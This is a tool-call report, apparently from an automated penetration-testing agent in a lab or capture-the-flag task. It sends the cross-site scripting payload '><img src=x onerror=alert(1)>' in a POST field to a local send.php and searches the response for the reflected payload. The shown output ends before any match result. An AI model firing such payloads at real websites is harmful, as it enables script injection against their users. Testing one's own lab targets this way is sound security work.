# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: xss_img_payload_test
- **Call ID**: 3KslfQTZwtM5UmEj9CeOi8SM3sd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <img src=x onerror=alert(1)>
method: POST
post-params: fullname=><img src=x onerror=alert(1)>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32859/send.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32859/send.php)
[info] request packet (300 bytes):
POST /send.php HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 52
Content-Type: application/x-www-form-urlencoded

fullname=%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E
[info] remote 127.0.0.1:32859 is open
[info] dns: 165ns, connect: 268.299µs, server: 1.997959ms, total: 4.190047ms
[info] response: HTTP/1.1 302 Found (body size: 18568)
[info] response packet [size:18756] saved to /home/djx/yakit-projects/temp/http-response-2214897444.txt
[info] response packet too large (18756 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: <img src=x onerror=alert(1)>
``````````

## STDERR

(empty)
